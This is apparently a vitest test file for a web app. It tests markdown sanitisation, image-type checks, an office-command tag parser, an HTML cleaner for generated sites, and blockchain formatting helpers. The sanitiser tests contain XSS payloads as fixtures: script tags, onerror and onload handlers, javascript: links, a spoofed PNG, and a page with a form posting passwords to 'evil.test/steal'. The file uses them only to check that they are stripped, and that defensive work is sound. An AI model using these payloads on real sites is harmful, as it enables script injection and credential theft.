import { describe, expect, it } from "vitest";
import { cleanMarkdown, decodeImage } from "./shares";
import { renderShareMarkdown, safeHref, sanitizeHtml } from "./shareRender";

const ID = "0123456789abcdef0123456789abcdef";

describe("share page rendering", () => {
  it("escapes raw HTML and scripts", () => {
    const html = renderShareMarkdown('# Hi\n\n<script>alert(1)</script>\n\n<img src=x onerror=alert(1)>\n\nok <b onclick="x()">bold</b>', ID, 0);
    expect(html).not.toMatch(/<script|<img |<b[ >]/i);
    expect(html).toContain("&lt;script&gt;");
    expect(html).toContain("<h1>Hi</h1>");
  });

  it("keeps safe links and drops dangerous ones", () => {
    const html = renderShareMarkdown("[a](https://example.com/x?a=1&b=2) [b](javascript:alert(1)) [c](mailto:hi@example.com)", ID, 0);
    expect(html).toContain('href="https://example.com/x?a=1&amp;b=2"');
    expect(html).toContain('rel="nofollow noopener noreferrer ugc"');
    expect(html).not.toContain("javascript:");
    expect(html).toContain('href="mailto:hi@example.com"');
    expect(safeHref("data:text/html,hi")).toBeNull();
  });

  it("only shows the share's own images", () => {
    const html = renderShareMarkdown("![chart](share-image:0) ![x](share-image:5) ![y](https://evil.test/p.png)", ID, 1);
    expect(html).toContain(`src="/s/${ID}/img/0"`);
    expect(html).not.toContain("evil.test");
    expect(html).not.toContain("/img/5");
  });

  it("the allowlist strips anything Marked might let through", () => {
    expect(sanitizeHtml('<iframe src="x"></iframe><p style="color:red" class="a">t</p><img src="https://x">', ID)).toBe("&lt;iframe src=&quot;x&quot;&gt;&lt;/iframe&gt;<p>t</p>");
  });

  it("tables and task lists survive", () => {
    const html = renderShareMarkdown("| a | b |\n|---|:-:|\n| 1 | 2 |\n\n- [x] done", ID, 0);
    expect(html).toContain("<table>");
    expect(html).toContain('align="center"');
    expect(html).toMatch(/<input[^>]*type="checkbox"/);
  });
});

describe("share creation checks", () => {
  it("verifies image bytes match the claimed type", () => {
    const png = "data:image/png;base64," + btoa(String.fromCharCode(0x89, 0x50, 0x4e, 0x47, 13, 10, 26, 10, 0, 0, 0, 13, 73, 72, 68, 82));
    expect(decodeImage(png)?.mime).toBe("image/png");
    const fake = "data:image/png;base64," + btoa("<svg onload=alert(1)>hello world</svg>");
    expect(decodeImage(fake)).toBeNull();
  });
  it("drops dangling image refs and script links", () => {
    expect(cleanMarkdown("![a](share-image:0) ![b](share-image:3) [x](javascript:alert(1))", 1)).toBe("![a](share-image:0) b [x](#)");
  });
});

import { extractOfficeCommand, guessOfficeCommand } from "../shared/office";

describe("Jason's office commands", () => {
  it("pulls the tag out of the reply", () => {
    const r = extractOfficeCommand('Siap, semua ke ruang meeting sekarang!\n<office action="meeting" who="all"/>');
    expect(r.reply).toBe("Siap, semua ke ruang meeting sekarang!");
    expect(r.command).toEqual({ action: "meeting", who: "all" });
  });
  it("accepts a list of people and ignores unknown ids and actions", () => {
    expect(extractOfficeCommand('ok <office action="coffee" who="hana, leo, bob"/>').command).toEqual({ action: "coffee", who: ["hana", "leo"] });
    expect(extractOfficeCommand('ok <office action="fly" who="all"/>').command).toBeNull();
    expect(extractOfficeCommand("just chatting").command).toBeNull();
  });
  it("demo fallback understands English and Indonesian", () => {
    expect(guessOfficeCommand("kumpul di ruang meeting semua")?.action).toBe("meeting");
    expect(guessOfficeCommand("balik ke meja masing masing")?.action).toBe("home");
    expect(guessOfficeCommand("everyone take a break")?.action).toBe("break");
  });
});

import { cleanSiteHtml, extractHtml, previewHtml } from "../shared/site";

describe("Ravi's websites", () => {
  it("pulls the document out of a fenced reply", () => {
    expect(extractHtml("Here you go:\n```html\n<!doctype html><html><body>Hi</body></html>\n```")).toBe("<!doctype html><html><body>Hi</body></html>");
    expect(extractHtml("no html here")).toBeNull();
  });
  it("Omar's check removes anything that reaches outside the page", () => {
    const dirty = `<!doctype html><html><head><base href="https://evil.test/"><meta http-equiv="refresh" content="0;url=https://evil.test">
<link rel="stylesheet" href="https://cdn.evil.test/x.css"><link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Inter">
<script src="https://cdn.evil.test/x.js"></script></head><body><iframe src="https://evil.test"></iframe>
<form action="https://evil.test/steal" method="post"><input type="password" name="p"></form><a href="javascript:alert(1)">x</a>
<script>document.querySelector('form').onsubmit=e=>e.preventDefault()</script></body></html>`;
    const { html, fixes } = cleanSiteHtml(dirty);
    expect(html).not.toMatch(/evil\.test/);
    expect(html).toContain("fonts.googleapis.com");
    expect(html).toContain('action="#"');
    expect(html).not.toMatch(/type="password"/);
    expect(html).not.toContain("javascript:");
    expect(html).toContain("onsubmit"); // inline scripts stay (they run only in the sandbox)
    expect(html).toContain('name="viewport"');
    expect(fixes.length).toBeGreaterThan(4);
  });
  it("preview inlines the hero and adds a strict CSP", () => {
    const p = previewHtml('<html><head></head><body><img src="assets/hero.jpg"></body></html>', "data:image/jpeg;base64,AAAA");
    expect(p).toContain('src="data:image/jpeg;base64,AAAA"');
    expect(p).toMatch(/Content-Security-Policy[^>]*default-src 'none'/);
  });
});


import { ADDRESS_RE, decodeString, formatUnits, tokenFacts, TX_RE } from "./chain";

const hex = (t: string) => [...new TextEncoder().encode(t)].map((b) => b.toString(16).padStart(2, "0")).join("");

describe("Viktor's chain helpers", () => {
  it("formats raw token amounts", () => {
    expect(formatUnits(1234567890000000000000n, 18)).toBe("1,234.56789");
    expect(formatUnits(5n, 18, 8)).toBe("0");
    expect(formatUnits(1500000n, 6)).toBe("1.5");
  });
  it("decodes ABI strings and bytes32 names", () => {
    const abi = "0x" + "20".padStart(64, "0") + "4".padStart(64, "0") + hex("AGFL").padEnd(64, "0");
    expect(decodeString(abi)).toBe("AGFL");
    expect(decodeString("0x" + hex("MKR").padEnd(64, "0"))).toBe("MKR");
  });
  it("finds addresses and transaction hashes in text", () => {
    const t = "check 0x688d8c004af3c292330fea8af8a594adc8c3b0c8 and tx 0x" + "ab".repeat(32);
    expect(t.match(ADDRESS_RE)?.length).toBeGreaterThanOrEqual(1);
    expect(t.match(TX_RE)).toHaveLength(1);
  });
  it("token facts come from config, never from the model", () => {
    expect(tokenFacts({} as never)).toContain("not live yet");
    expect(tokenFacts({ AGFL_ADDRESS: "0xabc" } as never)).toContain("0xabc");
  });
});
